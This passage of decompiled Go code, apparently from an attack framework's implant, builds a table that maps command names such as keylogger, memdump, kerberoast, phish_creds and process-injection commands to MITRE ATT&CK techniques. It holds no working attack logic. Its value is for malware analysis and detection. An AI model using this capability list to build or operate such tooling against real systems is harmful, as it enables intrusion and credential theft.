  v471->data = (void *)v470;
  v473 = (`interface {}` **)runtime.mapassign_faststr(&`RTYPE_map[string][]interface {}`, v730, "sentinel", 8);
  v473[1] = (`interface {}` *)&unk_1;
  v473[2] = (`interface {}` *)&unk_1;
  if ( dword_B89DB0 != 0 )
  {
    v475 = runtime.gcWriteBarrier2();
    v474 = (`interface {}` *)v658;
    *v475 = v658;
    v475[1] = *v473;
  }
  else
  {
    v474 = (`interface {}` *)v658;
  }
  *v473 = v474;
  memset(&v769.Technique, 0, sizeof(v769.Technique));
  v769.Tactic = sDiscoveryTa000;
  v948 = (`[1]string` *)runtime.newobject(&`RTYPE_[1]string`);
  (*v948)[0].len = 33;
  (*v948)[0].str = (uint8 *)"Password Policy Discovery (T1201)";
  v769.Technique.array = (string *)v948;
  v769.Technique.len = 1;
  v769.Technique.cap = 1;
  v848 = v769;
  v657 = (`[1]interface {}` *)runtime.newobject(&`RTYPE_[1]interface {}`);
  v476 = runtime.convT(&RTYPE_main.MitreStruct, &v848);
  v477 = (`interface {}` *)v657;
  (*v657)[0].type = &RTYPE_main.MitreStruct;
  if ( dword_B89DB0 != 0 )
  {
    v478 = runtime.gcWriteBarrier2();
    *v478 = (void *)v476;
    v478[1] = v477->data;
  }
  v477->data = (void *)v476;
  v479 = (`interface {}` **)runtime.mapassign_faststr(&`RTYPE_map[string][]interface {}`, v730, "passpol", 7);
  v479[1] = (`interface {}` *)&unk_1;
  v479[2] = (`interface {}` *)&unk_1;
  if ( dword_B89DB0 != 0 )
  {
    v481 = runtime.gcWriteBarrier2();
    v480 = (`interface {}` *)v657;
    *v481 = v657;
    v481[1] = *v479;
  }
  else
  {
    v480 = (`interface {}` *)v657;
  }
  *v479 = v480;
  memset(&v768.Technique, 0, sizeof(v768.Technique));
  v768.Tactic = sDiscoveryTa000;
  v949 = (`[1]string` *)runtime.newobject(&`RTYPE_[1]string`);
  (*v949)[0].len = 46;
  (*v949)[0].str = (uint8 *)"System Network Configuration Discovery (T1016)";
  v768.Technique.array = (string *)v949;
  v768.Technique.len = 1;
  v768.Technique.cap = 1;
  v848 = v768;
  v656 = (`[1]interface {}` *)runtime.newobject(&`RTYPE_[1]interface {}`);
  v482 = runtime.convT(&RTYPE_main.MitreStruct, &v848);
  v483 = (`interface {}` *)v656;
  (*v656)[0].type = &RTYPE_main.MitreStruct;
  if ( dword_B89DB0 != 0 )
  {
    v484 = runtime.gcWriteBarrier2();
    *v484 = (void *)v482;
    v484[1] = v483->data;
  }
  v483->data = (void *)v482;
  v485 = (`interface {}` **)runtime.mapassign_faststr(&`RTYPE_map[string][]interface {}`, v730, "dnscache", 8);
  v485[1] = (`interface {}` *)&unk_1;
  v485[2] = (`interface {}` *)&unk_1;
  if ( dword_B89DB0 != 0 )
  {
    v487 = runtime.gcWriteBarrier2();
    v486 = (`interface {}` *)v656;
    *v487 = v656;
    v487[1] = *v485;
  }
  else
  {
    v486 = (`interface {}` *)v656;
  }
  *v485 = v486;
  memset(&v767.Technique, 0, sizeof(v767.Technique));
  v767.Tactic = sDiscoveryTa000;
  v950 = (`[1]string` *)runtime.newobject(&`RTYPE_[1]string`);
  (*v950)[0].len = 36;
  (*v950)[0].str = (uint8 *)"System Information Discovery (T1082)";
  v767.Technique.array = (string *)v950;
  v767.Technique.len = 1;
  v767.Technique.cap = 1;
  v848 = v767;
  v655 = (`[1]interface {}` *)runtime.newobject(&`RTYPE_[1]interface {}`);
  v488 = runtime.convT(&RTYPE_main.MitreStruct, &v848);
  v489 = (`interface {}` *)v655;
  (*v655)[0].type = &RTYPE_main.MitreStruct;
  if ( dword_B89DB0 != 0 )
  {
    v490 = runtime.gcWriteBarrier2();
    *v490 = (void *)v488;
    v490[1] = v489->data;
  }
  v489->data = (void *)v488;
  v491 = (`interface {}` **)runtime.mapassign_faststr(&`RTYPE_map[string][]interface {}`, v730, "sysinfo", 7);
  v491[1] = (`interface {}` *)&unk_1;
  v491[2] = (`interface {}` *)&unk_1;
  if ( dword_B89DB0 != 0 )
  {
    v493 = runtime.gcWriteBarrier2();
    v492 = (`interface {}` *)v655;
    *v493 = v655;
    v493[1] = *v491;
  }
  else
  {
    v492 = (`interface {}` *)v655;
  }
  *v491 = v492;
  memset(&v766.Technique, 0, sizeof(v766.Technique));
  v766.Tactic = sDiscoveryTa000;
  v951 = (`[1]string` *)runtime.newobject(&`RTYPE_[1]string`);
  (*v951)[0].len = 35;
  (*v951)[0].str = (uint8 *)"Application Window Discovery (T1010";
  v766.Technique.array = (string *)v951;
  v766.Technique.len = 1;
  v766.Technique.cap = 1;
  v848 = v766;
  v654 = (`[1]interface {}` *)runtime.newobject(&`RTYPE_[1]interface {}`);
  v494 = runtime.convT(&RTYPE_main.MitreStruct, &v848);
  v495 = (`interface {}` *)v654;
  (*v654)[0].type = &RTYPE_main.MitreStruct;
  if ( dword_B89DB0 != 0 )
  {
    v496 = runtime.gcWriteBarrier2();
    *v496 = (void *)v494;
    v496[1] = v495->data;
  }
  v495->data = (void *)v494;
  v497 = (`interface {}` **)runtime.mapassign_faststr(&`RTYPE_map[string][]interface {}`, v730, "windowlist", 10);
  v497[1] = (`interface {}` *)&unk_1;
  v497[2] = (`interface {}` *)&unk_1;
  if ( dword_B89DB0 != 0 )
  {
    v499 = runtime.gcWriteBarrier2();
    v498 = (`interface {}` *)v654;
    *v499 = v654;
    v499[1] = *v497;
  }
  else
  {
    v498 = (`interface {}` *)v654;
  }
  *v497 = v498;
  memset(&v765.Technique, 0, sizeof(v765.Technique));
  v765.Tactic = sPrivilegeEscal;
  v952 = (`[1]string` *)runtime.newobject(&`RTYPE_[1]string`);
  (*v952)[0].len = 28;
  (*v952)[0].str = (uint8 *)"Scheduled Task (T1053 - 005)";
  v765.Technique.array = (string *)v952;
  v765.Technique.len = 1;
  v765.Technique.cap = 1;
  v848 = v765;
  v653 = (`[1]interface {}` *)runtime.newobject(&`RTYPE_[1]interface {}`);
  v500 = runtime.convT(&RTYPE_main.MitreStruct, &v848);
  v501 = (`interface {}` *)v653;
  (*v653)[0].type = &RTYPE_main.MitreStruct;
  if ( dword_B89DB0 != 0 )
  {
    v502 = runtime.gcWriteBarrier2();
    *v502 = (void *)v500;
    v502[1] = v501->data;
  }
  v501->data = (void *)v500;
  v503 = (`interface {}` **)runtime.mapassign_faststr(&`RTYPE_map[string][]interface {}`, v730, "schtquery", 9);
  v503[1] = (`interface {}` *)&unk_1;
  v503[2] = (`interface {}` *)&unk_1;
  if ( dword_B89DB0 != 0 )
  {
    v505 = runtime.gcWriteBarrier2();
    v504 = (`interface {}` *)v653;
    *v505 = v653;
    v505[1] = *v503;
  }
  else
  {
    v504 = (`interface {}` *)v653;
  }
  *v503 = v504;
  memset(&v764.Technique, 0, sizeof(v764.Technique));
  v764.Tactic = sDiscoveryTa000;
  v953 = (`[2]string` *)runtime.newobject(&`RTYPE_[2]string`);
  (*v953)[0].len = 31;
  (*v953)[0].str = (uint8 *)"Network Share Discovery (T1135)";
  (*v953)[1].len = 36;
  (*v953)[1].str = (uint8 *)"File and Directory Discovery (T1083)";
  v764.Technique.array = (string *)v953;
  v764.Technique.len = 2;
  v764.Technique.cap = 2;
  v848 = v764;
  v652 = (`[1]interface {}` *)runtime.newobject(&`RTYPE_[1]interface {}`);
  v506 = runtime.convT(&RTYPE_main.MitreStruct, &v848);
  v507 = (`interface {}` *)v652;
  (*v652)[0].type = &RTYPE_main.MitreStruct;
  if ( dword_B89DB0 != 0 )
  {
    v508 = runtime.gcWriteBarrier2();
    *v508 = (void *)v506;
    v508[1] = v507->data;
  }
  v507->data = (void *)v506;
  v509 = (`interface {}` **)runtime.mapassign_faststr(&`RTYPE_map[string][]interface {}`, v730, "sharescan", 9);
  v509[1] = (`interface {}` *)&unk_1;
  v509[2] = (`interface {}` *)&unk_1;
  if ( dword_B89DB0 != 0 )
  {
    v511 = runtime.gcWriteBarrier2();
    v510 = (`interface {}` *)v652;
    *v511 = v652;
    v511[1] = *v509;
  }
  else
  {
    v510 = (`interface {}` *)v652;
  }
  *v509 = v510;
  memset(&v763.Technique, 0, sizeof(v763.Technique));
  v763.Tactic = sCollectionTa00;
  v954 = (`[1]string` *)runtime.newobject(&`RTYPE_[1]string`);
  (*v954)[0].len = 39;
  (*v954)[0].str = (uint8 *)"Input Capture: Keylogging (T1056 - 001)";
  v763.Technique.array = (string *)v954;
  v763.Technique.len = 1;
  v763.Technique.cap = 1;
  v848 = v763;
  memset(&v762.Technique, 0, sizeof(v762.Technique));
  v762.Tactic = sCredentialAcce;
  v955 = (`[1]string` *)runtime.newobject(&`RTYPE_[1]string`);
  (*v955)[0].len = 52;
  (*v955)[0].str = (uint8 *)"Input Capture: Web Portal Capture (T1056 - 002, 003)";
  v762.Technique.array = (string *)v955;
  v762.Technique.len = 1;
  v762.Technique.cap = 1;
  v808 = v762;
  v651 = (`[2]interface {}` *)runtime.newobject(&`RTYPE_[2]interface {}`);
  v512 = runtime.convT(&RTYPE_main.MitreStruct, &v848);
  v513 = (`interface {}` *)v651;
  (*v651)[0].type = &RTYPE_main.MitreStruct;
  if ( dword_B89DB0 != 0 )
  {
    v514 = runtime.gcWriteBarrier2();
    *v514 = (void *)v512;
    v514[1] = v513->data;
  }
  v513->data = (void *)v512;
  v515 = runtime.convT(&RTYPE_main.MitreStruct, &v808);
  v516 = (`interface {}` *)v651;
  (*v651)[1].type = &RTYPE_main.MitreStruct;
  if ( dword_B89DB0 != 0 )
  {
    v517 = runtime.gcWriteBarrier2();
    *v517 = (void *)v515;
    v517[1] = v516[1].data;
  }
  v516[1].data = (void *)v515;
  v518 = (`interface {}` **)runtime.mapassign_faststr(&`RTYPE_map[string][]interface {}`, v730, "keylogger", 9);
  v518[1] = (`interface {}` *)&unk_2;
  v518[2] = (`interface {}` *)&unk_2;
  if ( dword_B89DB0 != 0 )
  {
    v520 = runtime.gcWriteBarrier2();
    v519 = (`interface {}` *)v651;
    *v520 = v651;
    v520[1] = *v518;
  }
  else
  {
    v519 = (`interface {}` *)v651;
  }
  *v518 = v519;
  memset(&v761.Technique, 0, sizeof(v761.Technique));
  v761.Tactic = sDefenseEvasion;
  v956 = (`[1]string` *)runtime.newobject(&`RTYPE_[1]string`);
  (*v956)[0].len = 31;
  (*v956)[0].str = (uint8 *)"Process Injection (T1055 - 002)";
  v761.Technique.array = (string *)v956;
  v761.Technique.len = 1;
  v761.Technique.cap = 1;
  v808 = v761;
  v650 = (`[1]interface {}` *)runtime.newobject(&`RTYPE_[1]interface {}`);
  v521 = runtime.convT(&RTYPE_main.MitreStruct, &v808);
  v522 = (`interface {}` *)v650;
  (*v650)[0].type = &RTYPE_main.MitreStruct;
  if ( dword_B89DB0 != 0 )
  {
    v523 = runtime.gcWriteBarrier2();
    *v523 = (void *)v521;
    v523[1] = v522->data;
  }
  v522->data = (void *)v521;
  v524 = (`interface {}` **)runtime.mapassign_faststr(&`RTYPE_map[string][]interface {}`, v730, "shinject_ex", 11);
  v524[1] = (`interface {}` *)&unk_1;
  v524[2] = (`interface {}` *)&unk_1;
  if ( dword_B89DB0 != 0 )
  {
    v526 = runtime.gcWriteBarrier2();
    v525 = (`interface {}` *)v650;
    *v526 = v650;
    v526[1] = *v524;
  }
  else
  {
    v525 = (`interface {}` *)v650;
  }
  *v524 = v525;
  memset(&v759.Technique, 0, sizeof(v759.Technique));
  v759.Tactic = sDiscoveryTa000;
  v957 = (`[2]string` *)runtime.newobject(&`RTYPE_[2]string`);
  (*v957)[0].len = 25;
  (*v957)[0].str = (uint8 *)"Process Discovery (T1057)";
  (*v957)[1].len = 31;
  (*v957)[1].str = (uint8 *)"Remote System Discovery (T1018)";
  v759.Technique.array = (string *)v957;
  v759.Technique.len = 2;
  v759.Technique.cap = 2;
  v808 = v759;
  v649 = (`[1]interface {}` *)runtime.newobject(&`RTYPE_[1]interface {}`);
  v527 = runtime.convT(&RTYPE_main.MitreStruct, &v808);
  v528 = (`interface {}` *)v649;
  (*v649)[0].type = &RTYPE_main.MitreStruct;
  if ( dword_B89DB0 != 0 )
  {
    v529 = runtime.gcWriteBarrier2();
    *v529 = (void *)v527;
    v529[1] = v528->data;
  }
  v528->data = (void *)v527;
  v530 = (`interface {}` **)runtime.mapassign_faststr(&`RTYPE_map[string][]interface {}`, v730, "ps_exvault", 5);
  v530[1] = (`interface {}` *)&unk_1;
  v530[2] = (`interface {}` *)&unk_1;
  if ( dword_B89DB0 != 0 )
  {
    v532 = runtime.gcWriteBarrier2();
    v531 = (`interface {}` *)v649;
    *v532 = v649;
    v532[1] = *v530;
  }
  else
  {
    v531 = (`interface {}` *)v649;
  }
  *v530 = v531;
  memset(&v758.Technique, 0, sizeof(v758.Technique));
  v758.Tactic = sDiscoveryTa000;
  v958 = (`[1]string` *)runtime.newobject(&`RTYPE_[1]string`);
  (*v958)[0].len = 36;
  (*v958)[0].str = (uint8 *)"File and Directory Discovery (T1083)";
  v758.Technique.array = (string *)v958;
  v758.Technique.len = 1;
  v758.Technique.cap = 1;
  v808 = v758;
  v648 = (`[1]interface {}` *)runtime.newobject(&`RTYPE_[1]interface {}`);
  v533 = runtime.convT(&RTYPE_main.MitreStruct, &v808);
  v534 = (`interface {}` *)v648;
  (*v648)[0].type = &RTYPE_main.MitreStruct;
  if ( dword_B89DB0 != 0 )
  {
    v535 = runtime.gcWriteBarrier2();
    *v535 = (void *)v533;
    v535[1] = v534->data;
  }
  v534->data = (void *)v533;
  v536 = (`interface {}` **)runtime.mapassign_faststr(&`RTYPE_map[string][]interface {}`, v730, "preview", 7);
  v536[1] = (`interface {}` *)&unk_1;
  v536[2] = (`interface {}` *)&unk_1;
  if ( dword_B89DB0 != 0 )
  {
    v538 = runtime.gcWriteBarrier2();
    v537 = (`interface {}` *)v648;
    *v538 = v648;
    v538[1] = *v536;
  }
  else
  {
    v537 = (`interface {}` *)v648;
  }
  *v536 = v537;
  memset(&v757.Technique, 0, sizeof(v757.Technique));
  v757.Tactic = sDiscoveryTa000;
  v959 = (`[1]string` *)runtime.newobject(&`RTYPE_[1]string`);
  (*v959)[0].len = 46;
  (*v959)[0].str = (uint8 *)"System Network Configuration Discovery (T1016)";
  v757.Technique.array = (string *)v959;
  v757.Technique.len = 1;
  v757.Technique.cap = 1;
  v808 = v757;
  v647 = (`[1]interface {}` *)runtime.newobject(&`RTYPE_[1]interface {}`);
  v539 = runtime.convT(&RTYPE_main.MitreStruct, &v808);
  v540 = (`interface {}` *)v647;
  (*v647)[0].type = &RTYPE_main.MitreStruct;
  if ( dword_B89DB0 != 0 )
  {
    v541 = runtime.gcWriteBarrier2();
    *v541 = (void *)v539;
    v541[1] = v540->data;
  }
  v540->data = (void *)v539;
  v542 = (`interface {}` **)runtime.mapassign_faststr(&`RTYPE_map[string][]interface {}`, v730, "lookup", 6);
  v542[1] = (`interface {}` *)&unk_1;
  v542[2] = (`interface {}` *)&unk_1;
  if ( dword_B89DB0 != 0 )
  {
    v544 = runtime.gcWriteBarrier2();
    v543 = (`interface {}` *)v647;
    *v544 = v647;
    v544[1] = *v542;
  }
  else
  {
    v543 = (`interface {}` *)v647;
  }
  *v542 = v543;
  memset(&v756.Technique, 0, sizeof(v756.Technique));
  v756.Tactic = sDiscoveryTa000;
  v960 = (`[1]string` *)runtime.newobject(&`RTYPE_[1]string`);
  (*v960)[0].len = 26;
  (*v960)[0].str = (uint8 *)"Software Discovery (T1418)";
  v756.Technique.array = (string *)v960;
  v756.Technique.len = 1;
  v756.Technique.cap = 1;
  v808 = v756;
  v646 = (`[1]interface {}` *)runtime.newobject(&`RTYPE_[1]interface {}`);
  v545 = runtime.convT(&RTYPE_main.MitreStruct, &v808);
  v546 = (`interface {}` *)v646;
  (*v646)[0].type = &RTYPE_main.MitreStruct;
  if ( dword_B89DB0 != 0 )
  {
    v547 = runtime.gcWriteBarrier2();
    *v547 = (void *)v545;
    v547[1] = v546->data;
  }
  v546->data = (void *)v545;
  v548 = (`interface {}` **)runtime.mapassign_faststr(&`RTYPE_map[string][]interface {}`, v730, "applist", 7);
  v548[1] = (`interface {}` *)&unk_1;
  v548[2] = (`interface {}` *)&unk_1;
  if ( dword_B89DB0 != 0 )
  {
    v550 = runtime.gcWriteBarrier2();
    v549 = (`interface {}` *)v646;
    *v550 = v646;
    v550[1] = *v548;
  }
  else
  {
    v549 = (`interface {}` *)v646;
  }
  *v548 = v549;
  memset(&v755.Technique, 0, sizeof(v755.Technique));
  v755.Tactic = sCredentialAcce;
  v961 = (`[1]string` *)runtime.newobject(&`RTYPE_[1]string`);
  (*v961)[0].len = 33;
  (*v961)[0].str = (uint8 *)"OS Credential Dumping (T1003.001)";
  v755.Technique.array = (string *)v961;
  v755.Technique.len = 1;
  v755.Technique.cap = 1;
  v808 = v755;
  v645 = (`[1]interface {}` *)runtime.newobject(&`RTYPE_[1]interface {}`);
  v551 = runtime.convT(&RTYPE_main.MitreStruct, &v808);
  v552 = (`interface {}` *)v645;
  (*v645)[0].type = &RTYPE_main.MitreStruct;
  if ( dword_B89DB0 != 0 )
  {
    v553 = runtime.gcWriteBarrier2();
    *v553 = (void *)v551;
    v553[1] = v552->data;
  }
  v552->data = (void *)v551;
  v554 = (`interface {}` **)runtime.mapassign_faststr(&`RTYPE_map[string][]interface {}`, v730, "memdump", 7);
  v554[1] = (`interface {}` *)&unk_1;
  v554[2] = (`interface {}` *)&unk_1;
  if ( dword_B89DB0 != 0 )
  {
    v556 = runtime.gcWriteBarrier2();
    v555 = (`interface {}` *)v645;
    *v556 = v645;
    v556[1] = *v554;
  }
  else
  {
    v555 = (`interface {}` *)v645;
  }
  *v554 = v555;
  memset(&v754.Technique, 0, sizeof(v754.Technique));
  v754.Tactic = sPrivilegeEscal;
  v962 = (`[1]string` *)runtime.newobject(&`RTYPE_[1]string`);
  (*v962)[0].len = 44;
  (*v962)[0].str = (uint8 *)"Access Token Manipulation (T1134 - 001, 003)";
  v754.Technique.array = (string *)v962;
  v754.Technique.len = 1;
  v754.Technique.cap = 1;
  v808 = v754;
  v644 = (`[1]interface {}` *)runtime.newobject(&`RTYPE_[1]interface {}`);
  v557 = runtime.convT(&RTYPE_main.MitreStruct, &v808);
  v558 = (`interface {}` *)v644;
  (*v644)[0].type = &RTYPE_main.MitreStruct;
  if ( dword_B89DB0 != 0 )
  {
    v559 = runtime.gcWriteBarrier2();
    *v559 = (void *)v557;
    v559[1] = v558->data;
  }
  v558->data = (void *)v557;
  v560 = (`interface {}` **)runtime.mapassign_faststr(&`RTYPE_map[string][]interface {}`, v730, "addpriv", 7);
  v560[1] = (`interface {}` *)&unk_1;
  v560[2] = (`interface {}` *)&unk_1;
  if ( dword_B89DB0 != 0 )
  {
    v562 = runtime.gcWriteBarrier2();
    v561 = (`interface {}` *)v644;
    *v562 = v644;
    v562[1] = *v560;
  }
  else
  {
    v561 = (`interface {}` *)v644;
  }
  *v560 = v561;
  memset(&v753.Technique, 0, sizeof(v753.Technique));
  v753.Tactic = sDiscoveryTa000;
  v963 = (`[1]string` *)runtime.newobject(&`RTYPE_[1]string`);
  (*v963)[0].len = 36;
  (*v963)[0].str = (uint8 *)"File and Directory Discovery (T1083)";
  v753.Technique.array = (string *)v963;
  v753.Technique.len = 1;
  v753.Technique.cap = 1;
  v808 = v753;
  v643 = (`[1]interface {}` *)runtime.newobject(&`RTYPE_[1]interface {}`);
  v563 = runtime.convT(&RTYPE_main.MitreStruct, &v808);
  v564 = (`interface {}` *)v643;
  (*v643)[0].type = &RTYPE_main.MitreStruct;
  if ( dword_B89DB0 != 0 )
  {
    v565 = runtime.gcWriteBarrier2();
    *v565 = (void *)v563;
    v565[1] = v564->data;
  }
  v564->data = (void *)v563;
  v566 = (`interface {}` **)runtime.mapassign_faststr(&`RTYPE_map[string][]interface {}`, v730, "fileinfo", 8);
  v566[1] = (`interface {}` *)&unk_1;
  v566[2] = (`interface {}` *)&unk_1;
  if ( dword_B89DB0 != 0 )
  {
    v568 = runtime.gcWriteBarrier2();
    v567 = (`interface {}` *)v643;
    *v568 = v643;
    v568[1] = *v566;
  }
  else
  {
    v567 = (`interface {}` *)v643;
  }
  *v566 = v567;
  memset(&v752.Technique, 0, sizeof(v752.Technique));
  v752.Tactic = sDiscoveryTa000;
  v964 = (`[1]string` *)runtime.newobject(&`RTYPE_[1]string`);
  (*v964)[0].len = 12;
  (*v964)[0].str = (uint8 *)"Hooking (NA)";
  v752.Technique.array = (string *)v964;
  v752.Technique.len = 1;
  v752.Technique.cap = 1;
  v808 = v752;
  v642 = (`[1]interface {}` *)runtime.newobject(&`RTYPE_[1]interface {}`);
  v569 = runtime.convT(&RTYPE_main.MitreStruct, &v808);
  v570 = (`interface {}` *)v642;
  (*v642)[0].type = &RTYPE_main.MitreStruct;
  if ( dword_B89DB0 != 0 )
  {
    v571 = runtime.gcWriteBarrier2();
    *v571 = (void *)v569;
    v571[1] = v570->data;
  }
  v570->data = (void *)v569;
  v572 = (`interface {}` **)runtime.mapassign_faststr(&`RTYPE_map[string][]interface {}`, v730, "detect_hooks", 12);
  v572[1] = (`interface {}` *)&unk_1;
  v572[2] = (`interface {}` *)&unk_1;
  if ( dword_B89DB0 != 0 )
  {
    v574 = runtime.gcWriteBarrier2();
    v573 = (`interface {}` *)v642;
    *v574 = v642;
    v574[1] = *v572;
  }
  else
  {
    v573 = (`interface {}` *)v642;
  }
  *v572 = v573;
  memset(&v751.Technique, 0, sizeof(v751.Technique));
  v751.Tactic = sDiscoveryTa000;
  v965 = (`[1]string` *)runtime.newobject(&`RTYPE_[1]string`);
  (*v965)[0].len = 60;
  (*v965)[0].str = (uint8 *)"Steal or Forge Kerberos Tickets: Kerberoasting (T1558 - 003)";
  v751.Technique.array = (string *)v965;
  v751.Technique.len = 1;
  v751.Technique.cap = 1;
  v808 = v751;
  v861 = (`[1]interface {}` *)runtime.newobject(&`RTYPE_[1]interface {}`);
  v575 = (void *)runtime.convT(&RTYPE_main.MitreStruct, &v808);
  (*v861)[0].type = &RTYPE_main.MitreStruct;
  if ( dword_B89DB0 != 0 )
  {
    v576 = runtime.gcWriteBarrier2();
    *v576 = v575;
    v576[1] = (*v861)[0].data;
  }
  (*v861)[0].data = v575;
  v577 = (`interface {}` **)runtime.mapassign_faststr(&`RTYPE_map[string][]interface {}`, v730, "kerberoast", 10);
  v577[1] = (`interface {}` *)&unk_1;
  v577[2] = (`interface {}` *)&unk_1;
  if ( dword_B89DB0 != 0 )
  {
    v579 = runtime.gcWriteBarrier2();
    v578 = (`interface {}` *)v861;
    *v579 = v861;
    v579[1] = *v577;
  }
  else
  {
    v578 = (`interface {}` *)v861;
  }
  *v577 = v578;
  memset(&v750.Technique, 0, sizeof(v750.Technique));
  v750.Tactic = sDiscoveryTa000;
  v966 = (`[1]string` *)runtime.newobject(&`RTYPE_[1]string`);
  (*v966)[0].len = 31;
  (*v966)[0].str = (uint8 *)"Remote System Discovery (T1018)";
  v750.Technique.array = (string *)v966;
  v750.Technique.len = 1;
  v750.Technique.cap = 1;
  v808 = v750;
  v860 = (`[1]interface {}` *)runtime.newobject(&`RTYPE_[1]interface {}`);
  v580 = (void *)runtime.convT(&RTYPE_main.MitreStruct, &v808);
  (*v860)[0].type = &RTYPE_main.MitreStruct;
  if ( dword_B89DB0 != 0 )
  {
    v581 = runtime.gcWriteBarrier2();
    *v581 = v580;
    v581[1] = (*v860)[0].data;
  }
  (*v860)[0].data = v580;
  v582 = (`interface {}` **)runtime.mapassign_faststr(&`RTYPE_map[string][]interface {}`, v730, "icmp_ping", 9);
  v582[1] = (`interface {}` *)&unk_1;
  v582[2] = (`interface {}` *)&unk_1;
  if ( dword_B89DB0 != 0 )
  {
    v584 = runtime.gcWriteBarrier2();
    v583 = (`interface {}` *)v860;
    *v584 = v860;
    v584[1] = *v582;
  }
  else
  {
    v583 = (`interface {}` *)v860;
  }
  *v582 = v583;
  memset(&v748.Technique, 0, sizeof(v748.Technique));
  v748.Tactic = sCredentialAcce;
  v967 = (`[1]string` *)runtime.newobject(&`RTYPE_[1]string`);
  (*v967)[0].len = 27;
  (*v967)[0].str = (uint8 *)"Input Capture (T1056 - 002)";
  v748.Technique.array = (string *)v967;
  v748.Technique.len = 1;
  v748.Technique.cap = 1;
  v808 = v748;
  v859 = (`[1]interface {}` *)runtime.newobject(&`RTYPE_[1]interface {}`);
  v585 = (void *)runtime.convT(&RTYPE_main.MitreStruct, &v808);
  (*v859)[0].type = &RTYPE_main.MitreStruct;
  if ( dword_B89DB0 != 0 )
  {
    v586 = runtime.gcWriteBarrier2();
    *v586 = v585;
    v586[1] = (*v859)[0].data;
  }
  (*v859)[0].data = v585;
  v587 = (`interface {}` **)runtime.mapassign_faststr(&`RTYPE_map[string][]interface {}`, v730, "phish_creds", 11);
  v587[1] = (`interface {}` *)&unk_1;
  v587[2] = (`interface {}` *)&unk_1;
  if ( dword_B89DB0 != 0 )
  {
    v589 = runtime.gcWriteBarrier2();
    v588 = (`interface {}` *)v859;
    *v589 = v859;
    v589[1] = *v587;
  }
  else
  {
    v588 = (`interface {}` *)v859;
  }
  *v587 = v588;
  memset(&v747.Technique, 0, sizeof(v747.Technique));
  v747.Tactic = sDefenseEvasion;
  v968 = (`[1]string` *)runtime.newobject(&`RTYPE_[1]string`);
  (*v968)[0].len = 31;
  (*v968)[0].str = (uint8 *)"Process Injection (T1055 - 001)";
  v747.Technique.array = (string *)v968;
  v747.Technique.len = 1;
  v747.Technique.cap = 1;
  v808 = v747;
  v858 = (`[1]interface {}` *)runtime.newobject(&`RTYPE_[1]interface {}`);
  v590 = (void *)runtime.convT(&RTYPE_main.MitreStruct, &v808);
  (*v858)[0].type = &RTYPE_main.MitreStruct;
  if ( dword_B89DB0 != 0 )
  {
    v591 = runtime.gcWriteBarrier2();
    *v591 = v590;
    v591[1] = (*v858)[0].data;
  }
  (*v858)[0].data = v590;
  v592 = (`interface {}` **)runtime.mapassign_faststr(&`RTYPE_map[string][]interface {}`, v730, "phantom_thread", 14);
  v592[1] = (`interface {}` *)&unk_1;
  v592[2] = (`interface {}` *)&unk_1;
  if ( dword_B89DB0 != 0 )
  {
    v594 = runtime.gcWriteBarrier2();
    v593 = (`interface {}` *)v858;
    *v594 = v858;
    v594[1] = *v592;
  }
  else
  {
    v593 = (`interface {}` *)v858;
  }
  *v592 = v593;
  memset(&v746.Technique, 0, sizeof(v746.Technique));
  v746.Tactic = sImpactTa0040;
  v969 = (`[1]string` *)runtime.newobject(&`RTYPE_[1]string`);
  (*v969)[0].len = 20;
  (*v969)[0].str = (uint8 *)"Service Stop (T1489)";
  v746.Technique.array = (string *)v969;
  v746.Technique.len = 1;
  v746.Technique.cap = 1;
  v808 = v746;
  v857 = (`[1]interface {}` *)runtime.newobject(&`RTYPE_[1]interface {}`);
  v595 = (void *)runtime.convT(&RTYPE_main.MitreStruct, &v808);
  (*v857)[0].type = &RTYPE_main.MitreStruct;
  if ( dword_B89DB0 != 0 )
  {
    v596 = runtime.gcWriteBarrier2();
    *v596 = v595;
    v596[1] = (*v857)[0].data;
  }
  (*v857)[0].data = v595;
  v597 = (`interface {}` **)runtime.mapassign_faststr(&`RTYPE_map[string][]interface {}`, v730, "scstop", 6);
  v597[1] = (`interface {}` *)&unk_1;
  v597[2] = (`interface {}` *)&unk_1;
  if ( dword_B89DB0 != 0 )
  {
    v599 = runtime.gcWriteBarrier2();
    v598 = (`interface {}` *)v857;
    *v599 = v857;
    v599[1] = *v597;
  }
  else
  {
    v598 = (`interface {}` *)v857;
  }
  *v597 = v598;
  memset(&v745.Technique, 0, sizeof(v745.Technique));
  v745.Tactic = sCommandAndCont;
  v970 = (`[1]string` *)runtime.newobject(&`RTYPE_[1]string`);
  (*v970)[0].len = 13;
  (*v970)[0].str = (uint8 *)"Proxy (T1090)";
  v745.Technique.array = (string *)v970;
  v745.Technique.len = 1;
  v745.Technique.cap = 1;
  v808 = v745;
  v856 = (`[1]interface {}` *)runtime.newobject(&`RTYPE_[1]interface {}`);
  v600 = (void *)runtime.convT(&RTYPE_main.MitreStruct, &v808);
  (*v856)[0].type = &RTYPE_main.MitreStruct;
  if ( dword_B89DB0 != 0 )
  {
    v601 = runtime.gcWriteBarrier2();
    *v601 = v600;
    v601[1] = (*v856)[0].data;
  }
  (*v856)[0].data = v600;
  v602 = (`interface {}` **)runtime.mapassign_faststr(&`RTYPE_map[string][]interface {}`, v730, "rportfwd(CHANGE)", 8);
  v602[1] = (`interface {}` *)&unk_1;
  v602[2] = (`interface {}` *)&unk_1;
  if ( dword_B89DB0 != 0 )
  {
    v604 = runtime.gcWriteBarrier2();
    v603 = (`interface {}` *)v856;
    *v604 = v856;
    v604[1] = *v602;
  }
  else
  {
    v603 = (`interface {}` *)v856;
  }
  *v602 = v603;
  memset(&v744.Technique, 0, sizeof(v744.Technique));
  v744.Tactic = sDefenseEvasion;
  v971 = (`[1]string` *)runtime.newobject(&`RTYPE_[1]string`);
  (*v971)[0].len = 36;
  (*v971)[0].str = (uint8 *)"Process Injection (T1055 - 001, 002)";
  v744.Technique.array = (string *)v971;
  v744.Technique.len = 1;
  v744.Technique.cap = 1;
  v808 = v744;
  v855 = (`[1]interface {}` *)runtime.newobject(&`RTYPE_[1]interface {}`);
  v605 = (void *)runtime.convT(&RTYPE_main.MitreStruct, &v808);
  (*v855)[0].type = &RTYPE_main.MitreStruct;
  if ( dword_B89DB0 != 0 )
  {
    v606 = runtime.gcWriteBarrier2();
    *v606 = v605;
    v606[1] = (*v855)[0].data;
  }
  (*v855)[0].data = v605;
  v607 = (`interface {}` **)runtime.mapassign_faststr(&`RTYPE_map[string][]interface {}`, v730, "memexec", 7);
  v607[1] = (`interface {}` *)&unk_1;
  v607[2] = (`interface {}` *)&unk_1;
